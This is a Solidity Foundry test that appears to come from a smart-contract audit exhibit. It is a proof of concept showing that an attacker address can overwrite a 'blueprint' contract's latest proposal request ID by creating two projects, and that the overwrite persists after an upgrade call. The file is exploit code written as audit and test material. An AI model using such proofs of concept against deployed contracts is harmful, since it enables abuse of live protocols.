// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_573_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        address attacker = address(0xBEEF);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);

        bytes32 projectA = keccak256("projectA");
        bytes32 projectB = keccak256("projectB");
        string memory param = "param";
        string memory url = "url";

        vm.startPrank(attacker);
        bytes32 reqA = blueprint.createProjectIDAndProposalRequest(projectA, param, url);
        bytes32 reqB = blueprint.createProjectIDAndProposalRequest(projectB, param, url);
        // Overwrite: latestProposalRequestID[attacker] is now reqB, not reqA
        assertEq(blueprint.getLatestProposalRequestID(attacker), reqB, "overwrite did not happen");
        // Call upgradeProject on A; overwrite persists
        blueprint.upgradeProject(projectA);
        assertEq(blueprint.getLatestProposalRequestID(attacker), reqB, "overwrite not persisted");
        vm.stopPrank();
    }
}
